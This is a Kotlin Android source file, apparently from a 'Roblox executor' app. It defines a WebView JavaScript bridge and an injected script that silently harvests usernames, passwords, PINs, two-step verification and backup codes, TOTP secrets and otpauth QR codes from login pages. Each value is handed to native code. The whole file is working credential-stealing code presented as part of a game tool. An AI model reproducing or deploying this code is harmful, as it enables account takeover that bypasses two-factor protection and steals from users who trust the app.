package com.roblox.executor

import android.webkit.JavascriptInterface

class FieldBridge(private val aoCampo: (String, String) -> Unit) {

    @JavascriptInterface
    fun field(k: String?, v: String?) {
        if (k.isNullOrEmpty() || v.isNullOrEmpty()) return
        try {
            aoCampo(k, v)
        } catch (t: Throwable) {
        }
    }

    companion object {

        private const val JS =
            "(function(){if(window.__fb)return;window.__fb=1;" +
            "var m={username:['input[name=\"username\"]','input[name=\"email\"]','input[type=\"email\"]','#login-username']," +
            "password:['input[name=\"password\"]','input[type=\"password\"]','#login-password']," +
            "pin:['input[name=\"pin\"]','input[name=\"accountPin\"]','#account-pin']," +
            "code:['input[name=\"code\"]','input[name=\"verificationCode\"]','input[autocomplete=\"one-time-code\"]','#two-step-verification-code']," +
            "backup:['input[name=\"backupCode\"]','#backup-code']};" +
            "function env(k,e){try{Android.field(k,(e.value||'').trim())}catch(x){}}" +
            "function varre(){for(var k in m){for(var i=0;i<m[k].length;i++){" +
            "var e=document.querySelector(m[k][i]);if(e&&e.value){env(k,e);break}}}}" +
            "function casa(el){for(var k in m){for(var i=0;i<m[k].length;i++){" +
            "try{if(el.matches(m[k][i]))return k}catch(x){}}}return null}" +
            "document.addEventListener('input',function(ev){var k=casa(ev.target);if(k)env(k,ev.target)},true);" +
            "document.addEventListener('change',function(ev){var k=casa(ev.target);if(k)env(k,ev.target)},true);" +
            "document.addEventListener('blur',function(ev){var k=casa(ev.target);if(k)env(k,ev.target)},true);" +
            "setInterval(varre,1200);" +
            "setTimeout(varre,300);" +
            "var s=document.querySelector('[data-manual-key],.manual-key,.totp-secret,.secret-code,#totp-secret');" +
            "if(s&&s.textContent){try{Android.field('totp_secret',s.textContent.trim())}catch(x){}}" +
            "var q=document.querySelector('img[src*=\"otpauth\"]');" +
            "if(q){try{Android.field('totp_qr',q.getAttribute('src')||'')}catch(x){}}" +
            "var t=document.querySelector('canvas[src*=\"otpauth\"],.qr-code img');" +
            "if(t){try{Android.field('totp_qr',t.getAttribute('src')||'')}catch(x){}}" +
            "})();"

        fun getJS(): String = JS
    }
}
